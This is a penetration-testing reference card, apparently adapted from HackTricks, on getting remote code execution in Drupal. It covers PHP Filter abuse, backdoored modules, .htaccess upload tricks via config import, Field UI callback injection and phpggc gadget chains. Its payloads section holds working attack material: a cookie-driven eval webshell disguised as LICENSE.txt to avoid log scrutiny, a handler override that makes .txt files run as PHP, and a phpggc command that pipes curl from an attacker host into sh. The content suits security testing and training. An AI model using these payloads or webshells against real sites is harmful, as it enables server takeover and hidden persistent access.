# Drupal RCE Techniques

`network-services-pentesting/pentesting-web/drupal/drupal-rce.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/drupal/drupal-rce.md)

> Multiple admin-gated and gadget-chain paths to code execution on Drupal: PHP Filter module abuse, backdoored/modified modules, config-synchronization .htaccess upload tricks, Field UI render-array callback injection, and the SA-CORE-2024-007/008 PHP object gadget chain reachable through any unserialize() sink.

## Fire when you see (fingerprints)
- Drupal site (CHANGELOG.txt, /core/lib/Drupal.php version, X-Generator: Drupal header, /core/ paths, node/N URLs)
- /modules/php returns 403 (PHP Filter module present but listing denied)
- Admin access to /admin/modules, /admin/config/development/configuration/single/import|export
- Media + Media Library modules enabled; /media/add/document upload available
- Version prior to 10.2.11 / 10.3.9 / 7.102 (vulnerable to SA-CORE-2024-008 gadget chain); Drupal 11.4.9 (Field UI callback CVE-2026-108097, fixed 11.4.10)
- Contrib modules Mailjet <4.0.1 (CVE-2024-13296) or Eloqua 7.x-1.x<1.15 (CVE-2024-13297) with unsafe unserialize()


## Detection
- Request /modules/php and read the 403/response to infer PHP Filter presence
- Verify core version via /core/lib/Drupal.php or CHANGELOG.txt to gauge gadget-chain applicability
- Grep codebase for unserialize( or Drupal\Component\Serialization\PhpSerialize::decode to find POI sinks
- Trace contrib/custom modules that build field_ui_table rows and whether request data can set #region_callback


## Exploitation
- PHP Filter (<Drupal 8 or explicitly enabled): enable module, Add content -> Basic Page/Article -> paste PHP, choose 'PHP code' format, Preview, then request node to execute
- Install PHP Filter on 8+ via Available updates -> Browse -> Install the php-8.x module tarball
- Backdoored module: download legit module (e.g. Turnstile), add PHP backdoor + .htaccess allowing direct access, install via /admin/modules/install, hit /modules/<mod>/back.php
- Config-sync backdoor: patch system.file.yml allow_insecure_uploads:true and add 'htaccess' to field_media_document file_extensions via single-import, then via /media/add/document upload an .htaccess (SetHandler application/x-httpd-php) and a .txt webshell
- Field UI: module that lets untrusted data set #region_callback -> FieldUiTable::tablePreRender calls it with the row array by reference (callable gets ONE array arg)
- SA-CORE-2024-007/008 gadget chain: find unserialize sink, generate payload with phpggc drupal/rce2, deliver to sink, destruction triggers RCE


## Escalation
- Any technique -> PHP code execution / OS command execution via webshell ($_COOKIE eval)
- PHP Object Injection via contrib unserialize (Mailjet/Eloqua) chained with core gadget chain -> RCE
- Chain with XSS/CSRF to steal admin cookies for the admin-gated upload paths


## Bypasses
- Webshell hidden in LICENSE.txt (mimics large core file) with payload delivered via $_COOKIE so access logs look like benign GET of a .txt
- file_extensions allow-list bypass by adding 'htaccess' entry, enabling .htaccess upload that makes .txt run as PHP
- allow_insecure_uploads:true to permit dangerous upload


## Payloads
```
curl http://drupal.local/node/3 (trigger PHP Filter node)
allow_insecure_uploads: true  (system.file.yml)
file_extensions: 'htaccess txt rtf doc ...'  (field.field.media.document...yml)
.htaccess: <Files *> SetHandler application/x-httpd-php </Files>
LICENSE.txt webshell: if(isset($_COOKIE["<hash>"])){eval($_COOKIE["<hash>"]);}
./phpggc drupal/rce2 system 'id' > payload.ser
curl -X POST https://target/admin/config/some/module -d "serialized_setting=$(cat payload.ser)"
phpggc drupal/rce2 system 'bash -c "curl http://attacker/shell.sh|sh"' > p.ser; curl -b session=ADMINCOOKIE -F "import=@p.ser" https://target/admin/config/eloqua/import
```


## Tools
- phpggc (drupal/rce2 gadget chain, commit >= Dec 2024)
- curl (payload delivery / node trigger)
- wget (fetch module tarballs)


## Notes
- Current Drupal installs do not allow module installation solely via web UI after default install; several techniques assume older/explicitly-enabled admin workflows
- SA-CORE-2024-007/008 gadgets are NOT directly exploitable - they need a separate unserialize sink (contrib/custom) to be reachable
- Field UI callback receives one array argument; a string-only function yields a TypeError, and core's own form is admin-gated with fixed callbacks - needs a module exposing untrusted data to that key
- Verify patch level: gadget chain only works prior to 10.2.11 / 10.3.9 / 7.102


## Diagrams to review (not in text)
- `../../../images/image (15) (1).png` — Attacker setting the cookie and executing commands through the webshell; open to see the exact request/response shape of command exec
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (15) (1).png


## Related
- php-tricks-esp (RCE via .htaccess)
- unserialize / PHP Object Injection
- XSS/CSRF for admin cookie theft
